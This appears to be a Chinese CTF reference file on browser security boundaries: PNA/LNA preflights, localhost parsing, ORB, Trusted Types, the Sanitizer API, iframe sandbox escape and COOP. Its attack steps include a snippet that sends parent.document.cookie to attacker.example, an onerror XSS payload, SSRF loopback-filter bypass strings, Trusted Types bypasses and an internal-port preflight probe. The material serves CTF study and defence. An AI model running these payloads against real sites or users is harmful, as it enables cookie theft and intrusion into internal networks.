---
title: 浏览器安全边界：地址空间、PNA/LNA、Trusted Types 与 sandbox 逃逸
categories: ["web"]
topics: ["Private Network Access", "Local Network Access", "地址空间", "Trusted Types", "Sanitizer API", "iframe sandbox"]
signals: ["Access-Control-Request-Private-Network", "treat-as-public-address", "require-trusted-types-for", "allow-scripts allow-same-origin", "window.open 返回 null", "no-cors 读不到 body"]
load_when: 题目涉及跨源读内网或 localhost、CSP 里出现 trusted-types/require-trusted-types-for、iframe sandbox 组合可疑、或 window.open 返回 null 需要判断是 COOP 还是弹窗拦截时加载
---

# 浏览器安全边界：地址空间、PNA/LNA、Trusted Types 与 sandbox 逃逸

> **适用版本**：Chromium 96–156（PNA 预检已搁置、LNA 自 142 起弹权限提示；判定类结论标「需实测」）、Firefox 128+
> **最后更新**：2026-12-06
> **覆盖**：地址空间、PNA/LNA、`treat-as-public-address`、localhost 系解析、ORB、Trusted Types、Sanitizer、sandbox 逃逸、COOP 下 `window.open` 返 null
> **不覆盖**：COOP/COEP/CORP 见 `web-browser-isolation-coop-coep.md`；payload 见 `web-client-side-xss.md`；CSP 回退见 `web-csp-bypass-deep.md`；bot 链见 `web-browser-bot-xss-chain.md`

## 识别与 Triage

三信号之一即读本文：①请求发得出但**响应体恒为空**（`r.type==='opaque'`、Network 标 `(blocked:ORB)`）；②公网可达却**打不到 `127.0.0.1:8080`**，Network 多一条带 `Access-Control-Request-Private-Network: true` 的 `OPTIONS`；③`innerHTML=str` 抛 `TypeError`。

```bash
export T='https://target.example'
curl -sI "$T/" | tr -d '\r' | grep -iE 'content-security-policy|permissions-policy|cross-origin-'
curl -s -i -X OPTIONS "$T/api" -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: GET' -H 'Access-Control-Request-Private-Network: true' | head -20
curl -s "$T/frame" | grep -oiE 'sandbox="[^"]*"' | sort -u
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| `OPTIONS` 200 但无 `Access-Control-Allow-Private-Network` | 服务端未实现 PNA 预检 | 换通道：`<img>` 计时、DNS 重绑定、让 bot 直接导航 |
| `OPTIONS` 没发 | 目标判 public，或 LNA 未授权 | `treat-as-public-address` 改源侧空间，或先拿 LNA 权限 |
| `no-cors` 200 但 body 空 | ORB 按 MIME 嗅探拦了 body | 换可跨源加载类型，或走时序侧信道 |
| `innerHTML` 抛 TypeError | 开了 `require-trusted-types-for` | 找未强制 sink 或 `default` 策略 |
| `window.open` 返 `null` 但窗口开了 | 目标下 `COOP: same-origin` | 命名窗口 + `postMessage` |

## 核心知识点

### 1. 地址空间：public / private / local

浏览器给**发起方**与**目标**各定一个空间再比私密程度。`local`=`127.0.0.0/8`+`::1/128`；`private`=RFC1918 三段+`169.254.0.0/16`+`fc00::/7`+`fe80::/10`+IPv4-mapped IPv6；其余 `public`。排序 `local > private > public`，**只有目标更私密才触发额外检查**。判定看**解析后 IP 而非主机名**——DNS 应答可换空间，既给 rebinding 立足点，也是 PNA 对同源请求也发预检的原因。

### 2. PNA 预检：头、时序、同源也发

```
请求 OPTIONS /cat.gif  Origin: https://bar.example
     Access-Control-Request-Private-Network: true   ← 声明要去私网
响应 204  Access-Control-Allow-Origin: https://bar.example
     Access-Control-Allow-Private-Network: true     ← 目标放行
```

三个反直觉点全是考点：**①所有 mode 都发**（原文 "regardless of request method and mode"，含 `no-cors`）；**②同源也发**（原文 "also sent for same-origin requests, if the target IP address is more private than the initiator"）；**③预检失败等于请求没发生**——「内网端口扫不出」不一定是端口关着。

### 3. `treat-as-public-address`

**CSP 指令**（WICG PNA §2.4），非响应头：`Content-Security-Policy: treat-as-public-address`。它把本文档钉成 `public`，于是对 private/local 的请求全部跨空间、必发预检。**CTF 里用法是反的**：攻击者控制的托管页加这条去打同网段其它服务；防守方用它让「内网打内网」也走预检。

### 4. 版本落地阶段

| 版本 | 行为 |
|---|---|
| 96 | 仅安全上下文可发私网请求 |
| 98 / 102 | 试过 warning 预检，随后回滚（稳定性/兼容性） |
| 104 | 发预检但只在 DevTools 警告；**warning 超时 200ms**，强制模式 5s |
| 原计划 113 / 130 | 强制预检结果；**2024-10-09 宣布 on hold** |
| 138 | LNA opt-in：`chrome://flags/#local-network-access-check` → `Enabled (Blocking)` |
| 142 | LNA 权限提示上线（public→local/loopback；仅安全上下文可申请） |
| 145 | 权限拆 `local-network` 与 `loopback-network`（旧名留 alias） |
| 147 / 156 | 扩到 WebSocket/WebTransport；移除 `LocalNetworkAccessRestrictionsTemporaryOptOut` |

提前试强制 `--enable-features=PrivateNetworkAccessRespectPreflightResults`（98+）；关闭用 `InsecurePrivateNetworkRequestsAllowed(ForUrls)`；demo `https://lna-testing.notyetsecure.com/`。

**LNA 与 PNA 的差别**：PNA 是「预检 opt-in」，服务端不回 `ACA-PN` 打不通；LNA 是「权限门控」，用户点允许即放行。bot 是 142+ 且无交互时权限拿不到 → 内网路线基本死，转「让 bot 直接导航」（导航不受门控）或服务端 SSRF。mixed content 豁免判据：hostname 是私有 IP 字面量、是 `.local`、或 `fetch(u,{targetAddressSpace:"local"})`——**看字面量不看解析**。

### 5. localhost 系解析差异

| 写法 | 典型解析 | 空间 | 注意点 |
|---|---|---|---|
| `localhost` | hosts/DNS，可能 `127.0.0.1` 或 `::1` | local | 双栈机先试 `::1`，服务只听 IPv4 就连不上 |
| `127.0.0.1` | 字面量 | local | `127.1`/`2130706433`/`0x7f000001` 只在**服务端**过滤处可绕 |
| `[::1]` | 字面量 | local | 必须带方括号；SSRF 过滤器常漏 IPv6 |
| `*.localhost` | 规范要求解析到 loopback | local | `foo.localhost` 与 `localhost` **不同源** |
| `0.0.0.0` | 字面量；Linux connect 等价回环 | 2024-10 起纳入 PNA | insecure context 不得访问 `0.0.0.0/8`。**SSRF 与浏览器最易分歧处** |
| `127.0.0.1.nip.io` | 公网 DNS 返回回环 | 按解析 → local | 绕主机名黑名单的标准手法 |

**SSRF 到浏览器的桥**：服务端按**字符串**过滤（黑 `127.0.0.1`/`localhost`/`169.254`），浏览器按**解析后 IP**，不一致处即缺口：`http://0/`、`http://127.1/`、`http://[::ffff:127.0.0.1]/`、`http://0177.0.0.1/`。于是「curl 通但 bot 不通」是最常见误判。

### 6. ORB / CORB：`no-cors` 为何读不到 body

`fetch(u,{mode:'no-cors'})` 返回 **opaque**：`status` 恒 0、`headers` 空、`body` 空，规范行为。ORB（CORB 后继）在网络层再加一层：跨源 `no-cors` 响应若嗅探像 HTML/JSON/XML，直接注入空响应。绕过三条：**(a)** 换成浏览器愿当资源加载的类型（image/script/css/font）；**(b)** 用加载成败/耗时做侧信道；**(c)** 数据编码进 URL/重定向制造可观测差异。

### 7. Trusted Types：强制点与绕过

必须两条指令**同时**存在才生效：`require-trusted-types-for 'script'; trusted-types app-policy 'allow-duplicates'`。前者把 DOM XSS sink（`innerHTML`/`insertAdjacentHTML`/`document.write`/`eval`/`setTimeout(string)`/`script.src`）从「收 string」改为「只收 TrustedHTML/TrustedScript/TrustedScriptURL」。后者是策略名白名单，四型：`trusted-types;`（不限）、`'none'`（禁建）、`a b`、`a 'allow-duplicates'`；名字合法字符为字母数字加 `-#=_/@.%`，`*` 允许任意唯一名。**只配 `trusted-types` 不配 `require-trusted-types-for` 等于没强制**。`createPolicy()` 两条抛错路径：名字不在白名单；名字重复且未 `allow-duplicates`——抛错同时派发 `SecurityPolicyViolationEvent`，可反查策略名。绕过四类：**①未强制 sink**（`srcdoc`/`DOMParser`/`location`/`<base href>`）；**②`default` 策略恒等**（`createPolicy('default',{createHTML:s=>s})` 让强制失效）；**③polyfill 缺陷**（`defineProperty` 包 `innerHTML` 可借 iframe 原始 `Element.prototype` 绕）；**④策略对象挂 window**（调 `p.createHTML(evil)` 即得合法 TrustedHTML）。

### 8. Sanitizer API 边界

`setHTML()`/`parseHTML()` 这组 **safe 方法不走 Trusted Types**——已强制剥离 XSS-unsafe 内容。baseline 剥离：`<base>`/`<embed>`/`<frame>`/`<iframe>`/`<object>`/`<script>`、SVG `<script>`/`<use>`、**全部事件处理属性**、`javascript:` URL；`default` sanitizer 更严。坑：**unsafe 方法才是 XSS 面**（`setHTMLUnsafe` 接受任意 `SanitizerConfig`）；**mXSS 仍在**（`div.setHTML(s)` 后再 `other.innerHTML=div.innerHTML` 变不安全）；`allowAttributes:['onclick']` 能加回事件属性。

### 9. iframe sandbox 逃逸

MDN（strongly discouraged）：同源下同时给 `allow-scripts` 与 `allow-same-origin`，被嵌文档可自行 `removeAttribute('sandbox')`。逃逸一行：

```js
parent.document.querySelector('iframe').removeAttribute('sandbox');  // 等同普通同源 iframe
parent.document.body.innerHTML = '<img src=x onerror=alert(1)>';     // 甚至不必移除属性
```

高频误解（MDN 标注）：「a same-origin parent document can still access and interact with the iframe's DOM even if `allow-scripts` is not set」——**父页面读 iframe DOM 与 `allow-scripts` 无关**。其它边界：缺 `allow-same-origin` 时资源是特殊 origin、无 storage/cookie；重定向/弹窗/新标签继承同一套限制（除非 `allow-popups-to-escape-sandbox`）；`about:srcdoc` 用**嵌入方** URL 作 base。

### 10. COOP 下 `window.open` 返 `null` 的连锁

`Cross-Origin-Opener-Policy: same-origin` 让文档进独立 browsing context group，**跨源 opener 被切断**：`window.open('https://other/')` 返 `null`（窗口其实开了）；被开窗口 `window.opener` 也 `null`；`postMessage` 到已拿到的 `WindowProxy` 仍可用；`window.closed` 轮询与 `window.length` 计数失效。判读顺序：**(a)** 弹窗拦截（无新窗口）；**(b)** COOP 切断（窗口可见但 `null`）；**(c)** 隐含 `noopener`。

### 11. Permissions-Policy 与 `document.domain` 弃用

`Permissions-Policy` 管特性可用性，不是网络边界。CTF 关心：`document-domain=()`（禁用赋值；Chrome 115 起 setter 本就 immutable）、`clipboard-read`/`geolocation`/`camera`（需手势+权限，bot 题基本拿不到）。替代方案是 `postMessage()`/Channel Messaging；逃生口是响应头 `Origin-Agent-Cluster: ?0`，但**所有**相关文档都要发。
> COOP/COEP/CORP 完整取值与跨源隔离（`crossOriginIsolated`、SAB、Site Isolation）见 `web-browser-isolation-coop-coep.md`。

## 攻击链与解题流程

### Step 1：给目标与源各定一个地址空间

**目的**：先确定请求会不会触发额外检查，避免在不可能的方向上耗时间。

```bash
python3 -c "import ipaddress,socket
for h in ['target.example','127.0.0.1','10.1.2.3','0.0.0.0']:
    ip=socket.gethostbyname(h); a=ipaddress.ip_address(ip)
    print(h,'->',ip,'local' if a.is_loopback else 'private' if a.is_private or a.is_link_local else 'public')"
```

**失败分支**：多 A 记录 → 逐个判定，round-robin 造成「有时通有时不通」；解析失败但 `curl` 能通 → 你测的是服务端 SSRF，不是浏览器边界。

### Step 2：从 public 源构造跨空间请求

**目的**：逼浏览器走 PNA/LNA 判定，暴露服务端是否实现预检。

```html
<meta http-equiv="Content-Security-Policy" content="treat-as-public-address">
<script>
fetch('http://127.0.0.1:8080/api',{mode:'no-cors'})
  .then(()=>console.log('SENT')).catch(e=>console.log('BLOCKED',e));
const i=new Image(); i.onload=()=>console.log('IMG-OK'); i.onerror=()=>console.log('IMG-ERR');
i.src='http://127.0.0.1:8080/favicon.ico';
</script>
```

**失败分支**：页面是 `http://`（非安全上下文）→ Chrome 96+ 直接拒发私网请求，连预检都没有；`treat-as-public-address` 写 meta 对部分指令无效 → 改用响应头；bot 是 142+ → 走 LNA 权限而非预检，转 Step 4。

### Step 3：读预检回包判服务端能力

**目的**：区分「实现了 PNA」与「碰巧回了 204」。

```bash
curl -s -D- -o /dev/null -X OPTIONS 'http://127.0.0.1:8080/api' \
  -H 'Origin: https://evil.example' -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Private-Network: true' \
  | tr -d '\r' | grep -iE '^(HTTP/|access-control-)'
```

**失败分支**：回 `405`/`501` → 不支持 OPTIONS，预检必失败，改走 `<img>`/`<script>` 侧信道；回 `204` 但无 `ACA-PN` → 强制模式下等同失败；回 `ACAO: *` + `ACA-PN: true` → 配置者全放开。

### Step 4：TT 找策略名 / sandbox 逃逸 / 外带

**目的**：目标开 TT 就先找策略名；有 sandbox 同源组合就提权；最后把数据送回。

```js
document.addEventListener('securitypolicyviolation', e => console.log('[TT]', e.violatedDirective, e.sample));
try { document.createElement('div').innerHTML='<b>x</b>'; } catch(e){ console.log('TT-ENFORCED', e.message); }
Object.keys(window).filter(k=>{try{return window[k]&&typeof window[k].createHTML==='function'}catch{return false}});
// sandbox 同源组合：在 iframe 内执行
parent.document.querySelector('iframe').removeAttribute('sandbox');
location='https://attacker.example/leak?d='+encodeURIComponent(parent.document.cookie);
```

**失败分支**：只有 `trusted-types` 无 `require-trusted-types-for` → 没强制，按普通 XSS 打；`createPolicy` 抛错但事件 `sample` 为空 → 是「名字重复」而非「不在白名单」；只有 `allow-scripts` 无 `allow-same-origin` → `parent.document` 抛 `SecurityError`，改打 `postMessage` 协议缺陷；`connect-src 'self'` → 改 `img-src`/`form-action` 或 DNS 外带。

### Step 5：判 ORB 是否吃掉响应体

**目的**：确认「请求成功」≠「数据能读到」，避免把空 body 当服务端返回空。

```js
async function probe(u){const r=await fetch(u,{mode:'no-cors'});
  return {type:r.type,status:r.status,len:(await r.text()).length};}
probe('https://other.example/data.json');  // {opaque,0,0} → 被 opaque/ORB 挡
```

**失败分支**：`type` 恒 `opaque` → fetch 侧无法区分「ORB 拦了」与「本来就读不到」，换 `<img>` 或 `chrome://net-export`；回 `text/html` 且 `nosniff` → ORB 判定更激进；`Cross-Origin-Resource-Policy: cross-origin` → CORP 放行但 opaque 语义不变（CORP≠CORS）。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|---|---|---|
| PNA 预检缺失 | 服务端未实现 `ACA-PN` | warning 模式（104–129）下只报警；可做内网可达性探测 |
| `treat-as-public-address` | 能控托管页 CSP | 让「内网打内网」也走预检 |
| `0.0.0.0` 当回环 | Linux connect `0.0.0.0` 等价 `127.0.0.1` | 2024-10 起纳入 PNA；SSRF 过滤器常漏 |
| DNS 重绑定打同源 | 攻击者控 DNS 且 TTL 极短 | 首解析给公网 IP 过检查，二次给 `127.0.0.1` |
| ORB 白名单类型外带 | 响应是 image/script/css | `<script src>` 能执行；`<img>` 只判 onload/onerror，做 1-bit oracle |
| TT `default` 策略恒等 | 页面定义 `createHTML:s=>s` | 强制被完全绕过 |
| `setHTMLUnsafe` 当 sanitizer | unsafe 方法 + 可控 `SanitizerConfig` | 等价无过滤；`allowAttribute('onclick')` 能加回事件属性 |
| sandbox 同源组合逃逸 | `allow-scripts allow-same-origin` 且同源 | `removeAttribute('sandbox')` 一行逃逸 |
| `allow-popups-to-escape-sandbox` | 需从 sandbox 开新窗口 | 新上下文不带 sandbox 标志 |
| COOP 切断 opener | `COOP: same-origin` | `window.open` 返 `null`、`window.length` 失效 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
|---|---|---|---|
| `curl` | 7.80+ | 手工发 PNA 预检、读安全头 | Windows 自带偏旧，用 Git Bash 的 |
| `python3` | 3.9+ | 地址空间判定、预检批量探测 | 仅标准库 `ipaddress`/`socket`/`urllib` |
| Chromium | 104+（推荐 142+ 看 LNA） | 浏览器侧判定 | 加 `--enable-features=PrivateNetworkAccessRespectPreflightResults` 试强制 |
| Chrome DevTools | 任意 | 看 `(blocked:ORB)` 与 `securitypolicyviolation` | Network + Console |

**脚本 1：PNA 预检批量探针**

```python
#!/usr/bin/env python3
# usage: python3 pna_probe.py 127.0.0.1 8000 8080 3000
import sys, urllib.request, urllib.error

def probe(host, port, timeout=3.0):
    req = urllib.request.Request(f"http://{host}:{port}/", method="OPTIONS")
    for k, v in (("Origin", "https://evil.example"),
                 ("Access-Control-Request-Method", "GET"),
                 ("Access-Control-Request-Private-Network", "true")):
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.headers.get("Access-Control-Allow-Private-Network")
    except urllib.error.HTTPError as e:
        return e.code, None
    except Exception as e:
        return f"ERR:{type(e).__name__}", None

host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
for p in (sys.argv[2:] or ["8000", "8080", "3000", "5000"]):
    code, acpn = probe(host, p)
    print(f"{p:<6}{str(code):<16}{'PNA-OK' if str(acpn).lower() == 'true' else 'PNA-MISSING'}")
```

**脚本 2：Trusted Types 现场侦察（粘进 Console）**

```js
(() => {
  const rep = {enforced:false, policies:[], violations:[]};
  try { document.createElement('div').innerHTML='<b>1</b>'; }
  catch(e){ rep.enforced=true; rep.error=e.message; }
  document.addEventListener('securitypolicyviolation',
    e => rep.violations.push({dir:e.violatedDirective, sample:e.sample}));
  for (const k of Object.getOwnPropertyNames(window)) {
    try { const v=window[k]; if (v && typeof v.createHTML==='function') rep.policies.push(k); } catch {}
  }
  if (window.trustedTypes) {
    try { trustedTypes.createPolicy('default',{createHTML:s=>s}); rep.defaultWorks=true; }
    catch(e){ rep.defaultWorks=false; rep.defaultErr=e.message; }
  }
  console.log(JSON.stringify(rep,null,2)); return rep;
})();
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 以为 PNA 已强制 | 内网请求畅通无阻 | 130 的计划已 on hold；用 `--enable-features=PrivateNetworkAccessRespectPreflightResults` 模拟 |
| 把 LNA 当 PNA 测 | 服务端不回 `ACA-PN` 但请求成功 | 142+ 走权限门控，服务端无需配合 |
| `localhost` 打只听 IPv4 的服务 | 连接被拒但服务明明起着 | 双栈机可能先解析 `::1`；换 `127.0.0.1` |
| 把 opaque 当「服务端返回空」 | `r.text()` 长度 0 | `no-cors` 下 body 恒空是规范行为；换 `<img>` onload/onerror |
| 认为 CORP 能开 body | 加了 `Cross-Origin-Resource-Policy` 仍读不到 | CORP 只管「能否加载」，不解除 opaque |
| TT 只配一半 | `innerHTML` 正常赋值 | 检查 CSP 是否**同时**有两条指令 |
| 以为不给 `allow-scripts` 就安全 | 父页面仍能读 iframe DOM | MDN：该 token 只管 iframe 内脚本执行 |
| 以为 `allow-same-origin` 能造同源 | 跨源 iframe 仍 `SecurityError` | 该 token 只保留原 origin |
| `document.domain` 赋值无效 | 无报错但没生效 | 115+ immutable；查 `Origin-Agent-Cluster` 是否一致 |
| Sanitizer safe 方法仍被拦 | `setHTML` 抛 TypeError | safe 方法**不走** TT；查是否调到 `setHTMLUnsafe` |
| `treat-as-public-address` 写 meta 无效 | 请求仍不触发预检 | 部分 CSP 指令 meta 不支持；改响应头 |
| 地址空间按域名判定 | 换域名就绕过/失效 | 判定看**解析后 IP** |

## 进阶方向

- **PNA/LNA 指纹化**：批量探 `OPTIONS` 回包，按「是否实现 ACA-PN」给内网资产打标签。
- **ORB 侧信道系统化**：`<img>`/`<script>`/`<link>` 的 onload/onerror 与 `performance.getEntriesByName` 组合，把 1-bit oracle 扩成多 bit。
- **TT 策略审计**：静态扫 `createPolicy(` 与 `innerHTML`，重点找「default 恒等」与「策略挂 window」。
- **Sanitizer mXSS 变体**：关注 safe → string → sink 的往返路径，以及可控 `SanitizerConfig` 的属性白名单放大。

## 参考来源

1. Chrome for Developers — Private Network Access: introducing preflights — https://developer.chrome.com/blog/private-network-access-preflight（访问于 2026-12-06）
2. Chrome for Developers — Private Network Access preflights are on hold — https://developer.chrome.com/blog/pna-on-hold（访问于 2026-12-06）
3. Chrome for Developers — Local network access restrictions — https://developer.chrome.com/blog/local-network-access（访问于 2026-12-06）
4. Chrome for Developers — `document.domain` is now immutable — https://developer.chrome.com/blog/immutable-document-domain（访问于 2026-12-06）
5. MDN — `TrustedTypePolicyFactory.createPolicy()` — https://developer.mozilla.org/en-US/docs/Web/API/TrustedTypePolicyFactory/createPolicy（访问于 2026-12-06）
6. MDN — CSP: `trusted-types` — https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/trusted-types（访问于 2026-12-06）
7. MDN — HTML Sanitizer API — https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API（访问于 2026-12-06）
8. MDN — `<iframe>` element（sandbox 语义） — https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe（访问于 2026-12-06）
9. WICG — Private Network Access 规范草案 — https://wicg.github.io/private-network-access/（访问于 2026-12-06）
